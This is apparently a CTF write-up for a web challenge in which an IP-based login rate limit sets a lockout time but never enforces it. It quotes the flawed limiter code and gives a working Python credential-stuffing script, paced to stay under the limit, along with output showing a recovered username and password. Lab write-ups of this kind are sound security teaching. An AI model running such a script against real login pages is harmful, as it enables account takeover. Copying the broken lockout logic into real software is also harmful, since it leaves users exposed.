---
title: "CyLab: Fool the Lockout"
date: 2026-11-22T23:08:46+01:00
draft: false
summary: "Your friend is building a simple website with a login page. To stop brute forcing and credential stuffing, they’ve added an IP-based rate limit: exceed the attempt threshold and your IP is blocked for a while. They’re convinced this makes guessing credentials impossible."
# Platform / event, e.g. HackTheBox, TryHackMe, picoCTF
categories: ["CyLab Security Academy"]
# Techniques and tools, e.g. web, sqli, privesc, reversing, ghidra
tags: ["CyLab", "Web Exploitation", "Medium", "Credential Stuffing", "Rate Limit Bypass"]
---

## Overview

- **Platform:** CyLab Academy
- **Category:** Web Exploitation
- **Difficulty:** Medium

### Description
Your friend is building a simple website with a login page.

To stop brute forcing and credential stuffing, they’ve added an IP-based rate limit: exceed the attempt threshold and your IP is blocked for a while. They’re convinced this makes guessing credentials impossible.

To test their defense, they’ve:

Created a dummy account with a random username–password pair from public credential lists.
Given you those username and password lists.
Shared the full source code.
Can you bypass the rate limit, log in, and capture the flag?

## Solution

### Understanding the rate limiter
The site is a simple login form. From the source (`app.py`), I can see that the rate limiting tracks failed POST attempts per IP:
- 10 failed attempts max (`MAX_REQUESTS`)
- Counted over a 30-second window (`EPOCH_DURATION`)
- 120-second lockout (`LOCKOUT_DURATION`)

However, the enforcement really only happens here:
```python
if request_rates[client_ip]['num_requests'] > MAX_REQUESTS:
        if request_rates[client_ip]["lockout_until"] == -1:
            request_rates[client_ip]['lockout_until'] = curr_time + LOCKOUT_DURATION
            print("Account locked out")
            print(f"DB - {client_ip}:{request_rates[client_ip]}", flush=True)
        return True
return False
```

And `num_requests` is reset by `refresh_request_rates_db()`:
```python
if curr_time - epoch_start_time > EPOCH_DURATION:
    request_rates[client_ip]["num_requests"] = 0
```

So the `lockout_until` value is set, but it's never read. Nothing blocks a request based on it, so it's basically dead code. In other words, the effective rate limit here is 10 failed attempts per 30 seconds, forever. Credential stuffing will be slow, but absolutely possible. 

### Credential stuffing
With only 99 credential pairs (`username;password`) to try, we can simply add a `time.sleep(31)` to stay under 10 failed attempts per 30 seconds. Worst case, this will take ~5 minutes.

```python
#!/usr/bin/env python3
import requests, time

TARGET = "http://xebec.cylabacademy.net:10852/login"
CREDS  = "creds-dump.txt"
pairs = [l.strip().split(";", 1) for l in open(CREDS) if ";" in l]

for i, (user, pw) in enumerate(pairs):
    if i and i % 10 == 0:
        print("waiting 30s...")
        time.sleep(31)
    r = requests.post(TARGET, data={"username": user, "password": pw},
                      allow_redirects=False)
    if r.status_code == 302: # redirect = valid login
        print(f"Valid credentials: {user}:{pw}")
        break
    print(f"Attempting: {user}:{pw}")
else:
    print("no pair worked")
```

After nearly 5 minutes the script found a valid pair: 
```bash
$ python3 attack.py
...
Valid credentials: cecile:makaveli
```
After logging in with the credentials, we got the flag.

![alt text](image-1.png)